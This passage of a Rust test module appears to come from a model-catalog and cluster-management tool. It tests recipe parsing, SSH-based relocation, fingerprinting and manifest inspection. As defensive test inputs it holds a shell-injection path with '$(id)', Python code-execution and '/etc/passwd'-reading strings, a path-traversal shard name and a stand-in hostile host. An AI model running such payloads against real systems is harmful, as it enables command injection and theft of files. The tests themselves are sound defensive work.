            Some("b50dbc52a0c83b0cd2a44a372c1fb6b5e0e6827d22f2611c97d4d030f92f6b28")
        );

        let mut ds_files = BTreeMap::new();
        ds_files.insert(
            "config.py".into(),
            r#"
DFLY2_REPOSITORY = "local-inference-lab/DeepSeek-V4.1-Flash-DFly2"
DFLY2_REVISION = "1111111111111111111111111111111111111111"
"#
            .into(),
        );
        ds_files.insert(
            "recipe.py".into(),
            r#"
RECIPE = Recipe(
    name="deepseek41",
    served_model_name="DeepSeek-V4.1-Flash",
    checkpoints=(
        Checkpoint(
            alias="deepseek-v4.1-flash",
            repository="deepseek-ai/DeepSeek-V4.1-Flash-1017",
            revision="1bae0e1088993b9b82de08f59de5be5a34e42170",
            stored_bytes=510_286_023_000,
            device_bytes=306_557_453_640,
        ),
    ),
    context=1048576,
    ranks=MappingProxyType({world: RankCosts(1, 2, 8 << 30) for world in (2, 3, 4, 6)}),
)
"#
            .into(),
        );
        let ds = parse_recipe_folder(&ds_files);
        assert_eq!(ds.len(), 1);
        assert_eq!(ds[0].tp_sizes, vec![2, 3, 4, 6]);
        assert_eq!(ds[0].draft_repos.len(), 1);
        assert_eq!(ds[0].draft_repos[0].0, "dfly2");

        // Fork diffing: unchanged item omitted, override flagged, new item flagged.
        let mut fork_override = qwen[0].clone();
        fork_override.revision = "aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa".into();
        let mut fork_new = ds[0].clone();
        fork_new.recipe = "custom_model".into();
        fork_new.alias = "custom-v1".into();

        let diffed = diff_sources(vec![
            (
                "main".into(),
                Some(true),
                vec![qwen[0].clone(), ds[0].clone()],
            ),
            (
                "jmni".into(),
                None,
                vec![ds[0].clone(), fork_override, fork_new],
            ),
        ]);
        assert_eq!(diffed.len(), 4);
        assert_eq!(diffed[0].source_kind, "main");
        assert_eq!(diffed[1].source_kind, "main");
        assert_eq!(diffed[2].source_kind, "fork_override");
        assert_eq!(diffed[2].source_name, "jmni");
        assert_eq!(
            diffed[2].overrides_revision.as_deref(),
            Some("b9ce18a6887e18c089fdea8509a33e63429a3300")
        );
        assert_eq!(diffed[3].source_kind, "fork_new");
        assert_eq!(diffed[3].entry.alias, "custom-v1");
    }

    #[test]
    fn evaluates_python_integer_expressions() {
        let mut c = HashMap::new();
        c.insert("BASE".into(), 1000);
        assert_eq!(eval_py_int("16 << 30", &c), Some(16u64 << 30));
        assert_eq!(
            eval_py_int("1_491_026_420_236 + 16 * 357_052_416 + 8_558_149_632", &c),
            Some(1_491_026_420_236 + 16 * 357_052_416 + 8_558_149_632)
        );
        assert_eq!(eval_py_int("BASE + (2 << 10)", &c), Some(3048));
    }

    #[test]
    fn parses_hf_links_and_classifies_flare_core_branches() {
        assert_eq!(
            parse_hf_link("https://huggingface.co/JMNI-Labs/Qwen3.8-Flash-Next-CSF-QAD-FLARE"),
            Some(("JMNI-Labs/Qwen3.8-Flash-Next-CSF-QAD-FLARE".into(), None))
        );
        assert_eq!(
            parse_hf_link(
                "https://huggingface.co/local-inference-lab/DeepSeek-V4.1-Flash-1017-FLARE/tree/gb10"
            ),
            Some((
                "local-inference-lab/DeepSeek-V4.1-Flash-1017-FLARE".into(),
                Some("gb10".into())
            ))
        );
        assert_eq!(
            parse_hf_link("hf.co/JMNI-Labs/DeepSeek-V4.1-Flash-1017-FLARE/blob/gb10-tp4/README.md"),
            Some((
                "JMNI-Labs/DeepSeek-V4.1-Flash-1017-FLARE".into(),
                Some("gb10-tp4".into())
            ))
        );
        assert_eq!(
            parse_hf_link("JMNI-Labs/Qwen3.8-Flash-Next-CSF-QAD-FLARE@gb10-tp2"),
            Some((
                "JMNI-Labs/Qwen3.8-Flash-Next-CSF-QAD-FLARE".into(),
                Some("gb10-tp2".into())
            ))
        );
        assert_eq!(parse_hf_link("not-a-repo"), None);

        let gb10_tp2 = classify_core_branch("gb10-tp2").unwrap();
        assert_eq!(gb10_tp2.platform, "gb10");
        assert_eq!(gb10_tp2.tp_size, Some(2));
        assert!(!gb10_tp2.archive);
        assert_eq!(
            evaluate_branch_compat(&gb10_tp2, Some("gb10"), 2),
            (true, None)
        );
        assert!(!evaluate_branch_compat(&gb10_tp2, Some("gb10"), 1).0);

        let gb202 = classify_core_branch("gb202-preview").unwrap();
        assert_eq!(gb202.platform, "gb202");
        assert!(gb202.archive);
        assert!(!evaluate_branch_compat(&gb202, Some("gb10"), 4).0);

        let dated = classify_core_branch("gb10-tp2-mtp-20261102").unwrap();
        assert!(dated.archive);
        assert_eq!(dated.tp_size, Some(2));
        assert!(classify_core_branch("main").is_none());

        // Hardware detection from recorded two-Spark GB10 metrics store.
        let store = crate::metrics::tests::recorded();
        assert_eq!(detect_cluster_hardware(&store), (Some("gb10".into()), 2));

        // README run-flag extraction (matching real JMNI-Labs Qwen3.8 gb10-tp2 README format).
        let readme = r#"
## Running `gb10-tp2` across two DGX Sparks

```sh
# Rank 1 (peer Spark)
flare run --rank 1 --rendezvous 198.51.100.5:29800 \
  --embedding-table-storage ram \
  --mtp-draft-tokens 7 --mtp-adaptive-verification --mtp-adaptive-verification-alpha 0.5 \
  --gpus 0

# Rank 0 (head Spark)
flare run JMNI-Labs/Qwen3.8-Flash-Next-CSF-QAD-FLARE@gb10-tp2 \
  --rank 0 --rendezvous 0.0.0.0:29800 \
  --embedding-table-storage disk --embedding-table-workers 4 --embedding-table-resident-scales \
  --mtp-draft-tokens 7 --mtp-adaptive-verification --mtp-adaptive-verification-alpha 0.5 \
  --lossless-kv-compression gpu --host 0.0.0.0 --port 8000 --gpus 0
```
"#;
        let (cmds, flags) = extract_readme_run_recommendations(readme);
        assert_eq!(cmds.len(), 2);
        assert_eq!(flags.embedding_table_storage.as_deref(), Some("disk"));
        assert_eq!(flags.embedding_table_workers, Some(4));
        assert_eq!(flags.embedding_table_resident_scales, Some(true));
        assert_eq!(flags.mtp_draft_tokens, Some(7));
        assert_eq!(flags.mtp_adaptive_verification, Some(true));
        assert_eq!(flags.mtp_adaptive_verification_alpha, Some(0.5));
        assert_eq!(flags.lossless_kv_compression.as_deref(), Some("gpu"));
        assert_eq!(flags.port, Some(8000));

        // Memory-aware TP suggestion for large cores whose branch omits `-tpN`.
        let big_gb10 = CoreBranchVariant {
            revision: "gb10".into(),
            platform: "gb10".into(),
            tp_size: None,
            archive: false,
            target_commit: "deadbeef".into(),
            matches_cluster: true,
            compat_note: None,
            total_bytes: Some(483 * 1024 * 1024 * 1024),
            file_count: Some(12),
            has_engram: Some(true),
            has_publisher_json: Some(true),
            dir_name: "demo-gb10".into(),
            flare_command: String::new(),
            hf_command: String::new(),
            local_status: "not_downloaded",
            cached_on_nodes: Vec::new(),
        };
        let spark_mem = extract_per_node_mem_bytes(&store.live()).unwrap();
        assert!(spark_mem >= 100 * 1024 * 1024 * 1024);
        assert_eq!(
            infer_recommended_tp(Some(&big_gb10), &[], Some(spark_mem), 4),
            4
        );
        let small_gb10 = CoreBranchVariant {
            total_bytes: Some(40 * 1024 * 1024 * 1024),
            has_engram: Some(false),
            ..big_gb10
        };
        assert_eq!(
            infer_recommended_tp(Some(&small_gb10), &[], Some(spark_mem), 4),
            1
        );
    }

    #[tokio::test]
    async fn relocate_local_core_enforces_allowlist_quotes_paths_and_moves_to_cold_storage() {
        // 1. Remote mkdir command safely shell-quotes spaces and shell metacharacters.
        let quoted = build_remote_mkdir_cmd("/mnt/My Models/$(id)");
        assert_eq!(quoted, "mkdir -p -- '/mnt/My Models/$(id)'");

        let dir = std::env::temp_dir().join(format!("chaldea-relocate-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        let cores_dir = dir.join("cores");
        let models_dir = dir.join("cold");
        let state_dir = dir.join("state");
        fs::create_dir_all(cores_dir.join("demo-core")).unwrap();
        fs::write(cores_dir.join("demo-core/weights.bin"), b"test-weights").unwrap();
        fs::create_dir_all(&models_dir).unwrap();
        fs::create_dir_all(&state_dir).unwrap();

        let mut keys = crate::keys::Keys::open(&dir).unwrap();
        let _ = keys.create("ops").unwrap();
        let mut cfg = crate::config::Config {
            flare: PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fake-flare"),
            ..crate::config::Config::default()
        };
        cfg.catalog.cores_dir = Some(cores_dir.clone());
        cfg.catalog.models_dir = models_dir.clone();
        cfg.topology.nodes = vec!["spark-0".into(), "spark-1".into()];

        let store = Arc::new(Store::new());
        let flare = crate::flare::Flare::cli(cfg.flare.clone(), None, Vec::new());
        let app = Arc::new(App::new(cfg, flare, store, keys, None, state_dir));

        // 2. Unknown node is rejected before SSH is ever invoked.
        let err = relocate_local_core(
            &app,
            "ops",
            RelocateCoreRequest {
                dir_name: "demo-core".into(),
                destination: "node".into(),
                target_node: Some("evil-host.example.com".into()),
                delete_source: false,
                dry_run: false,
            },
        )
        .await
        .unwrap_err();
        assert!(
            matches!(err, CatalogError::BadRequest(ref m) if m.contains("unknown cluster node")),
            "expected unknown cluster node error, got {err:?}"
        );

        // 3. Local controller node is rejected to prevent self-overwrite + delete_source data loss.
        let err = relocate_local_core(
            &app,
            "ops",
            RelocateCoreRequest {
                dir_name: "demo-core".into(),
                destination: "node".into(),
                target_node: Some("localhost".into()),
                delete_source: true,
                dry_run: false,
            },
        )
        .await
        .unwrap_err();
        assert!(
            matches!(err, CatalogError::BadRequest(ref m) if m.contains("local controller")),
            "expected local controller error, got {err:?}"
        );

        // 4. Cold storage relocation runs as an async cancellable job and removes source when requested.
        let outcome = relocate_local_core(
            &app,
            "ops",
            RelocateCoreRequest {
                dir_name: "demo-core".into(),
                destination: "cold_storage".into(),
                target_node: None,
                delete_source: true,
                dry_run: false,
            },
        )
        .await
        .unwrap();
        let job_id = match outcome {
            RelocateOutcome::Started { job, .. } => job.id,
            RelocateOutcome::Preview(_) => panic!("expected Started outcome"),
        };
        let mut finished_job = None;
        for _ in 0..100 {
            let (cur, _) = app.catalog.download_snapshot();
            if let Some(j) = cur
                && j.id == job_id
                && j.state != DownloadState::Running
            {
                finished_job = Some(j);
                break;
            }
            tokio::time::sleep(Duration::from_millis(25)).await;
        }
        let done = finished_job.expect("relocate job should finish");
        assert_eq!(done.state, DownloadState::Succeeded, "{done:?}");
        assert!(!cores_dir.join("demo-core").exists());
        assert_eq!(
            fs::read(models_dir.join("demo-core/weights.bin")).unwrap(),
            b"test-weights"
        );

        let _ = fs::remove_dir_all(&dir);
    }

    #[tokio::test]
    async fn relocate_local_core_executes_ssh_candidate_fallback_and_fails_closed_on_delete() {
        use std::os::unix::fs::PermissionsExt;

        let dir = std::env::temp_dir().join(format!("chaldea-relocate-ssh-{}", std::process::id()));
        let _ = fs::remove_dir_all(&dir);
        // Use a space in cores_dir to verify remote shell quoting end-to-end.
        let cores_dir = dir.join("My Cores");
        let models_dir = dir.join("cold");
        let state_dir = dir.join("state");
        fs::create_dir_all(cores_dir.join("demo-core")).unwrap();
        fs::write(cores_dir.join("demo-core/weights.bin"), b"weights").unwrap();
        fs::create_dir_all(&models_dir).unwrap();
        fs::create_dir_all(&state_dir).unwrap();

        let ssh_log = dir.join("ssh.log");
        let rsync_log = dir.join("rsync.log");
        let fake_ssh = dir.join("fake-ssh");
        let fake_rsync = dir.join("fake-rsync");

        // fake-ssh fails on first candidate ("bad-alias") and succeeds on second ("spark-1").
        fs::write(
            &fake_ssh,
            format!(
                "#!/bin/sh\nprintf '%s\\n' \"$*\" >> '{}'\nfor a in \"$@\"; do\n  if [ \"$a\" = \"bad-alias\" ]; then exit 255; fi\ndone\nexit 0\n",
                ssh_log.display()
            ),
        )
        .unwrap();
        fs::set_permissions(&fake_ssh, fs::Permissions::from_mode(0o755)).unwrap();

        fs::write(
            &fake_rsync,
            format!(
                "#!/bin/sh\nprintf '%s\\n' \"$*\" >> '{}'\nexit 0\n",
                rsync_log.display()
            ),
        )
        .unwrap();
        fs::set_permissions(&fake_rsync, fs::Permissions::from_mode(0o755)).unwrap();

        let mut keys = crate::keys::Keys::open(&dir).unwrap();
        let _ = keys.create("ops").unwrap();
        let mut cfg = crate::config::Config {
            flare: PathBuf::from(env!("CARGO_MANIFEST_DIR")).join("tests/fake-flare"),
            ..crate::config::Config::default()
        };
        cfg.catalog.cores_dir = Some(cores_dir.clone());
        cfg.catalog.models_dir = models_dir.clone();
        cfg.topology.nodes = vec!["spark-0".into(), "spark-1".into()];
        cfg.ssh.nodes.insert("spark-1".into(), "bad-alias".into());

        let store = Arc::new(Store::new());
        let flare = crate::flare::Flare::cli(cfg.flare.clone(), None, Vec::new());
        let app = Arc::new(App::new(cfg, flare, store, keys, None, state_dir));

        let outcome = relocate_local_core_with_bins(
            &app,
            "ops",
            RelocateCoreRequest {
                dir_name: "demo-core".into(),
                destination: "node".into(),
                target_node: Some("spark-1".into()),
                delete_source: true,
                dry_run: false,
            },
            &fake_ssh,
            &fake_rsync,
        )
        .await
        .unwrap();
        let (job_id, target_node) = match outcome {
            RelocateOutcome::Started {
                job, target_node, ..
            } => (job.id, target_node),
            RelocateOutcome::Preview(_) => panic!("expected Started outcome"),
        };
        assert_eq!(target_node.as_deref(), Some("spark-1"));
        let mut finished_job = None;
        for _ in 0..100 {
            let (cur, _) = app.catalog.download_snapshot();
            if let Some(j) = cur
                && j.id == job_id
                && j.state != DownloadState::Running
            {
                finished_job = Some(j);
                break;
            }
            tokio::time::sleep(Duration::from_millis(25)).await;
        }
        let done = finished_job.expect("relocate node job should finish");
        assert_eq!(done.state, DownloadState::Succeeded, "{done:?}");
        assert!(!cores_dir.join("demo-core").exists());

        let ssh_calls = fs::read_to_string(&ssh_log).unwrap();
        let ssh_lines: Vec<&str> = ssh_calls.lines().collect();
        assert_eq!(
            ssh_lines.len(),
            2,
            "expected fallback from bad-alias to spark-1: {ssh_calls}"
        );
        assert!(ssh_lines[0].contains("bad-alias"));
        assert!(ssh_lines[1].contains("spark-1"));
        assert!(ssh_lines[1].contains("BatchMode=yes"));
        assert!(ssh_lines[1].contains("ConnectTimeout=10"));
        assert!(
            ssh_lines[1].contains(&format!("mkdir -p -- '{}'", cores_dir.display())),
            "remote mkdir must shell-quote space-containing cores_dir: {}",
            ssh_lines[1]
        );

        let rsync_call = fs::read_to_string(&rsync_log).unwrap();
        assert!(
            rsync_call.contains("-a -s --info=progress2 -e ssh -o BatchMode=yes -o StrictHostKeyChecking=accept-new -o ConnectTimeout=10 -o ServerAliveInterval=15 -o ServerAliveCountMax=3 --"),
            "unexpected rsync args: {rsync_call}"
        );
        assert!(rsync_call.contains(&format!("spark-1:{}/", cores_dir.display())));

        // Verify fail-closed when delete_source = true and Orbit (`flare ls`) is unavailable.
        fs::create_dir_all(cores_dir.join("keep-core")).unwrap();
        let mut keys2 = crate::keys::Keys::open(&dir).unwrap();
        let _ = keys2.create("ops2").unwrap();
        let mut cfg2 = crate::config::Config {
            flare: dir.join("nonexistent-flare"),
            ..crate::config::Config::default()
        };
        cfg2.catalog.cores_dir = Some(cores_dir.clone());
        cfg2.catalog.models_dir = models_dir.clone();
        let app2 = Arc::new(App::new(
            cfg2.clone(),
            crate::flare::Flare::cli(cfg2.flare.clone(), None, Vec::new()),
            Arc::new(Store::new()),
            keys2,
            None,
            dir.join("state2"),
        ));
        let err = relocate_local_core(
            &app2,
            "ops2",
            RelocateCoreRequest {
                dir_name: "keep-core".into(),
                destination: "cold_storage".into(),
                target_node: None,
                delete_source: true,
                dry_run: false,
            },
        )
        .await
        .unwrap_err();
        assert!(
            matches!(err, CatalogError::Conflict(ref m) if m.contains("Orbit")),
            "expected fail-closed Conflict on Orbit error, got {err:?}"
        );
        assert!(cores_dir.join("keep-core").exists());

        let _ = fs::remove_dir_all(&dir);
    }

    #[test]
    fn eval_py_int_handles_adversarial_and_malformed_inputs_without_panicking() {
        let mut consts = HashMap::new();
        consts.insert("BASE".to_owned(), 1024);
        consts.insert("HUGE".to_owned(), u64::MAX);

        let deep_parens = format!("{}1{}", "(".repeat(200), ")".repeat(200));
        let hostile_cases: Vec<&str> = vec![
            "",
            "   ",
            "1 / 0",
            "1 // 0",
            "HUGE + 1",
            "HUGE * 2",
            "1 - 2",
            "0 - 1",
            "__import__('os').system('id')",
            "open('/etc/passwd').read()",
            "BASE + UNKNOWN_CONST",
            "1 << 999",
            "((1 + 2)",
            "1 + 2))",
            "1 + * 2",
            "0xZZZ",
            "999999999999999999999999999999999999",
            "1.5 + 2.5",
        ];
        for expr in hostile_cases {
            assert_eq!(
                eval_py_int(expr, &consts),
                None,
                "expected None for hostile/malformed expr: {expr:?}"
            );
        }
        // Deeply nested valid expression either evaluates to 1 or returns None — never panics.
        let deep_res = eval_py_int(&deep_parens, &consts);
        assert!(deep_res == Some(1) || deep_res.is_none());
        // Sanity check valid expression with constants.
        assert_eq!(eval_py_int("BASE * 4 + 16", &consts), Some(4112));

        // Wire-format serialization round-trip pins every DownloadJob enum string.
        for (state, expected) in [
            (DownloadState::Running, "\"running\""),
            (DownloadState::Succeeded, "\"succeeded\""),
            (DownloadState::Failed, "\"failed\""),
            (DownloadState::Cancelled, "\"cancelled\""),
        ] {
            assert_eq!(serde_json::to_string(&state).unwrap(), expected);
            assert_eq!(
                serde_json::from_str::<DownloadState>(expected).unwrap(),
                state
            );
        }
        for (mode, expected) in [
            (DownloadMode::Hf, "\"hf\""),
            (DownloadMode::Flare, "\"flare\""),
            (DownloadMode::OrbitPush, "\"orbit_push\""),
        ] {
            assert_eq!(serde_json::to_string(&mode).unwrap(), expected);
            assert_eq!(
                serde_json::from_str::<DownloadMode>(expected).unwrap(),
                mode
            );
        }
        for (target, expected) in [
            (DownloadTarget::Models, "\"models\""),
            (DownloadTarget::Cores, "\"cores\""),
            (DownloadTarget::FlareCache, "\"flare_cache\""),
            (DownloadTarget::OrbitNodes, "\"orbit_nodes\""),
        ] {
            assert_eq!(serde_json::to_string(&target).unwrap(), expected);
            assert_eq!(
                serde_json::from_str::<DownloadTarget>(expected).unwrap(),
                target
            );
        }
    }

    #[test]
    fn fingerprints_local_dirs_matches_orbit_shards_and_detects_incomplete_downloads() {
        let root = std::env::temp_dir().join(format!(
            "chaldea-fp-test-{}-{}",
            std::process::id(),
            now_millis()
        ));
        let _ = fs::remove_dir_all(&root);
        fs::create_dir_all(&root).unwrap();

        // 1. Two directories with identical metadata & shard sizes produce identical fingerprints.
        let dir_a = root.join("model-a");
        let dir_b = root.join("model-b-renamed");
        let dir_diff_cfg = root.join("model-diff-cfg");
        for d in [&dir_a, &dir_b, &dir_diff_cfg] {
            fs::create_dir_all(d).unwrap();
            fs::write(d.join("model.safetensors"), vec![0u8; 4096]).unwrap();
        }
        fs::write(dir_a.join("config.json"), r#"{"arch":"deepseek","v":1}"#).unwrap();
        fs::write(dir_b.join("config.json"), r#"{"arch":"deepseek","v":1}"#).unwrap();
        fs::write(
            dir_diff_cfg.join("config.json"),
            r#"{"arch":"deepseek","v":2}"#,
        )
        .unwrap();

        let fp_a = compute_dir_fingerprint(&dir_a);
        let fp_b = compute_dir_fingerprint(&dir_b);
        let fp_c = compute_dir_fingerprint(&dir_diff_cfg);

        assert!(!fp_a.incomplete, "{:?}", fp_a.incomplete_reasons);
        assert_eq!(fp_a.weight_files, 1);
        assert_eq!(fp_a.metadata_files, 1);
        assert_eq!(fp_a.fingerprint, fp_b.fingerprint);
        assert_ne!(fp_a.fingerprint, fp_c.fingerprint);
        assert_eq!(fp_a.shard_fingerprint, fp_c.shard_fingerprint);

        // Orbit shard fingerprint matches local directory shard_fingerprint directly.
        let orbit_fp = compute_orbit_shard_fingerprint(&[crate::flare::CoreFile {
            name: "model.safetensors".to_owned(),
            size: 4096,
        }]);
        assert_eq!(orbit_fp, fp_a.shard_fingerprint);

        // 2. Partial download marker inside `.cache/huggingface/download/` is detected.
        let dir_partial = root.join("partial-hf");
        fs::create_dir_all(dir_partial.join(".cache/huggingface/download")).unwrap();
        fs::write(dir_partial.join("model.safetensors"), vec![0u8; 512]).unwrap();
        fs::write(
            dir_partial.join(".cache/huggingface/download/blob.incomplete"),
            b"half",
        )
        .unwrap();
        let fp_partial = compute_dir_fingerprint(&dir_partial);
        assert!(fp_partial.incomplete);
        assert!(
            fp_partial
                .incomplete_reasons
                .iter()
                .any(|r| r.contains("partial/incomplete"))
        );

        // 3. `model.safetensors.index.json` missing shard & traversal rejection.
        let dir_idx = root.join("missing-index-shard");
        fs::create_dir_all(&dir_idx).unwrap();
        fs::write(
            dir_idx.join("model-00001-of-00002.safetensors"),
            vec![1u8; 128],
        )
        .unwrap();
        fs::write(
            dir_idx.join("model.safetensors.index.json"),
            r#"{"weight_map":{"a":"model-00001-of-00002.safetensors","b":"model-00002-of-00002.safetensors","evil":"../escape.safetensors"}}"#,
        )
        .unwrap();
        let fp_idx = compute_dir_fingerprint(&dir_idx);
        assert!(fp_idx.incomplete);
        assert!(
            fp_idx
                .incomplete_reasons
                .iter()
                .any(|r| r.contains("missing 1/2 shard(s)"))
        );
        assert!(
            fp_idx
                .incomplete_reasons
                .iter()
                .any(|r| r.contains("invalid shard path"))
        );

        // 4. Sharded sequence missing shard without index.json.
        let dir_seq = root.join("missing-seq");
        fs::create_dir_all(&dir_seq).unwrap();
        fs::write(
            dir_seq.join("model-00001-of-00004.safetensors"),
            vec![1u8; 64],
        )
        .unwrap();
        fs::write(
            dir_seq.join("model-00002-of-00004.safetensors"),
            vec![1u8; 64],
        )
        .unwrap();
        let fp_seq = compute_dir_fingerprint(&dir_seq);
        assert!(fp_seq.incomplete);
        assert!(
            fp_seq
                .incomplete_reasons
                .iter()
                .any(|r| r.contains("missing 2/4 shard(s)"))
        );

        // 5. Zero-byte shard and weightless directory are flagged; symlinks are skipped.
        let dir_zero = root.join("zero-byte");
        fs::create_dir_all(&dir_zero).unwrap();
        fs::write(dir_zero.join("model.safetensors"), b"").unwrap();
        let fp_zero = compute_dir_fingerprint(&dir_zero);
        assert!(fp_zero.incomplete);
        assert!(
            fp_zero
                .incomplete_reasons
                .iter()
                .any(|r| r.contains("zero-byte"))
        );

        let dir_symlink = root.join("symlink-only");
        fs::create_dir_all(&dir_symlink).unwrap();
        fs::write(dir_symlink.join("config.json"), r#"{}"#).unwrap();
        #[cfg(unix)]
        std::os::unix::fs::symlink(
            dir_a.join("model.safetensors"),
            dir_symlink.join("model.safetensors"),
        )
        .unwrap();
        let fp_sym = compute_dir_fingerprint(&dir_symlink);
        assert_eq!(fp_sym.weight_files, 0);
        assert!(fp_sym.incomplete);

        // 6. Depth cap sets scan_truncated=true and suppresses fingerprint instead of falsely
        //    claiming complete with 0 weights.
        let dir_deep = root.join("deep-nested");
        let deep_leaf = dir_deep.join("l1/l2/l3/l4/l5");
        fs::create_dir_all(&deep_leaf).unwrap();
        fs::write(deep_leaf.join("deep.safetensors"), vec![1u8; 64]).unwrap();
        let fp_deep = compute_dir_fingerprint(&dir_deep);
        assert!(fp_deep.scan_truncated);
        assert!(fp_deep.fingerprint.is_none());

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn analyzes_orbit_cross_node_consistency_across_manifest_size_and_verification() {
        let fp1 = Some("aaa".to_owned());
        let fp2 = Some("bbb".to_owned());

        let mut ok_row = OrbitMatrixRow {
            display_name: "model.safetensors".to_owned(),
            per_node: BTreeMap::new(),
            saved_groups: Vec::new(),
            node_stats: BTreeMap::new(),
        };
        ok_row
            .node_stats
            .insert("spark-0".into(), (1000, true, fp1.clone()));
        ok_row
            .node_stats
            .insert("spark-1".into(), (1000, true, fp1.clone()));
        let (consistent, reasons, consensus, all_verified) = analyze_orbit_consistency(&ok_row);
        assert!(consistent);
        assert!(reasons.is_empty());
        assert_eq!(consensus.as_deref(), Some("aaa"));
        assert!(all_verified);

        let mut mismatch_row = ok_row;
        mismatch_row
            .node_stats
            .insert("spark-2".into(), (900, false, fp2));
        let (consistent, reasons, consensus, all_verified) =
            analyze_orbit_consistency(&mismatch_row);
        assert!(!consistent);
        assert!(reasons.iter().any(|r| r.contains("shard manifest differs")));
        assert!(
            reasons
                .iter()
                .any(|r| r.contains("cached byte size differs"))
        );
        assert!(
            reasons
                .iter()
                .any(|r| r.contains("verification state differs"))
        );
        assert!(consensus.is_none());
        assert!(!all_verified);

        let mut missing_files_row = OrbitMatrixRow {
            display_name: "model.safetensors".to_owned(),
            per_node: BTreeMap::new(),
            saved_groups: Vec::new(),
            node_stats: BTreeMap::new(),
        };
        missing_files_row
            .node_stats
            .insert("spark-0".into(), (1000, true, fp1));
        missing_files_row
            .node_stats
            .insert("spark-1".into(), (1000, true, None));
        let (consistent, reasons, consensus, _) = analyze_orbit_consistency(&missing_files_row);
        assert!(!consistent);
        assert!(
            reasons
                .iter()
                .any(|r| r.contains("shard file list missing"))
        );
        assert!(consensus.is_none());
    }

    #[test]
    fn inspects_diffusion_omni_and_diffusers_core_manifests() {
        let root =
            std::env::temp_dir().join(format!("chaldea-core-caps-test-{}", std::process::id()));
        let _ = fs::remove_dir_all(&root);

        // 1. Pure-diffusion core manifest (zero KV, image_editing, image_outputs).
        let diff_dir = root.join("flux-core");
        fs::create_dir_all(&diff_dir).unwrap();
        fs::write(
            diff_dir.join("manifest.json"),
            r#"{
              "kv_cache": {"layers": 0},
              "image_editing": true,
              "image_outputs": [{"width": 1024, "height": 1024}, {"width": 1280, "height": 720}],
              "graphs": [
                {"operation": "DIFFUSION_ENCODE"},
                {"operation": "DIFFUSION_DENOISE"},
                {"operation": "DIFFUSION_DECODE", "outputs": [{"kind": "IMAGE_RGB_U8"}]}
              ]
            }"#,
        )
        .unwrap();
        let diff = inspect_core_manifest_capabilities(&diff_dir).expect("diffusion caps");
        assert_eq!(diff.modality, "diffusion");
        assert_eq!(diff.source, "manifest.json");
        assert!(diff.zero_kv);
        assert!(diff.image_editing);
        assert_eq!(diff.resolutions, vec!["1024x1024", "1280x720"]);

        // M1: explicit kv_cache.layers > 0 on a diffusion core is respected, not overridden.
        let kv_diff_dir = root.join("kv-diff-core");
        fs::create_dir_all(&kv_diff_dir).unwrap();
        fs::write(
            kv_diff_dir.join("manifest.json"),
            r#"{"kv_cache": {"layers": 32}, "graphs": [{"operation": "DIFFUSION_DECODE"}]}"#,
        )
        .unwrap();
        let kv_diff = inspect_core_manifest_capabilities(&kv_diff_dir).expect("kv diff caps");
        assert_eq!(kv_diff.modality, "diffusion");
        assert!(!kv_diff.zero_kv);

        // 2. Omni core manifest (text + diffusion graphs in rank0/manifest.json).
        let omni_dir = root.join("omni-core");
        fs::create_dir_all(omni_dir.join("rank0")).unwrap();
        fs::write(
            omni_dir.join("rank0/manifest.json"),
            r#"{
              "graphs": [
                {"operation": "PREFILL", "outputs": [{"kind": "TEXT_TOKENS"}]},
                {"operation": "DIFFUSION_DECODE", "outputs": [{"kind": "IMAGE_RGB_U8"}]}
              ],
              "resolutions": ["1024x1024"]
            }"#,
        )
        .unwrap();
        let omni = inspect_core_manifest_capabilities(&omni_dir).expect("omni caps");
        assert_eq!(omni.modality, "omni");
        assert_eq!(omni.source, "rank0/manifest.json");
        assert!(!omni.zero_kv);
        assert_eq!(omni.resolutions, vec!["1024x1024"]);

        // 3. Diffusers pipeline checkpoint (model_index.json) distinguishes image pipelines from generic text pipelines.
        let diffusers_dir = root.join("z-image");
        fs::create_dir_all(&diffusers_dir).unwrap();
        fs::write(
            diffusers_dir.join("model_index.json"),
            r#"{"_class_name": "ZImagePipeline"}"#,
        )
        .unwrap();
        let diffusers = inspect_core_manifest_capabilities(&diffusers_dir).expect("diffusers caps");
        assert_eq!(diffusers.modality, "diffusion");
        assert_eq!(diffusers.source, "model_index.json");
        assert!(diffusers.zero_kv);

        let text_pipe_dir = root.join("text-pipe");
        fs::create_dir_all(&text_pipe_dir).unwrap();
        fs::write(
            text_pipe_dir.join("model_index.json"),
            r#"{"_class_name": "TextPipeline"}"#,
        )
        .unwrap();
        assert!(inspect_core_manifest_capabilities(&text_pipe_dir).is_none());

        // 4. Plain text checkpoint without manifest returns None.
        let plain_dir = root.join("plain");
        fs::create_dir_all(&plain_dir).unwrap();
        fs::write(plain_dir.join("config.json"), r#"{"model_type": "llama"}"#).unwrap();
        assert!(inspect_core_manifest_capabilities(&plain_dir).is_none());

        let _ = fs::remove_dir_all(&root);
    }

    #[test]
    fn discovers_and_classifies_hyperflare_diffusion_and_omni_recipes_and_core_repos() {
        let root =
            std::env::temp_dir().join(format!("chaldea-diff-recipes-test-{}", std::process::id()));
        let _ = fs::remove_dir_all(&root);
        let z_dir = root.join("hyperflare_diffusion_recipes/recipes/z_image_turbo");
        let c_dir = root.join("hyperflare_diffusion_recipes/recipes/cosmos3_super");
        fs::create_dir_all(&z_dir).unwrap();
        fs::create_dir_all(&c_dir).unwrap();

        fs::write(
            z_dir.join("recipe.py"),
            r#"
from hyperflare_diffusion_recipes.parameters import DiffusionResolutionsParameters
_Z_IMAGE_TURBO_STORED_BYTES = 32_832_339_790
_Z_IMAGE_TURBO_DEVICE_BYTES = 32_600_000_000
RECIPE = Recipe(
    name="z_image_turbo",
    served_model_name="Z-Image-Turbo",
    checkpoints=(
        Checkpoint(
            alias="z-image-turbo",
            repository="Tongyi-MAI/Z-Image-Turbo",
            revision="f332072aa78be7aecdf3ee76d5c247082da564a6",
            architecture="ZImageTransformer2DModel",
            stored_bytes=_Z_IMAGE_TURBO_STORED_BYTES,
            device_bytes=_Z_IMAGE_TURBO_DEVICE_BYTES,
        ),
    ),
    context=1024,
    page_tokens=0,
    ranks=MappingProxyType({1: RankCosts()}),
)
"#,
        )
        .unwrap();

        fs::write(
            c_dir.join("recipe.py"),
            r#"
from hyperflare_diffusion_recipes.parameters import DiffusionResolutionsParameters
PAGE_TOKENS = 64
RECIPE = Recipe(
    name="cosmos3_super",
    served_model_name="Cosmos3-Super",
    checkpoints=(
        Checkpoint(
            alias="cosmos3-super",
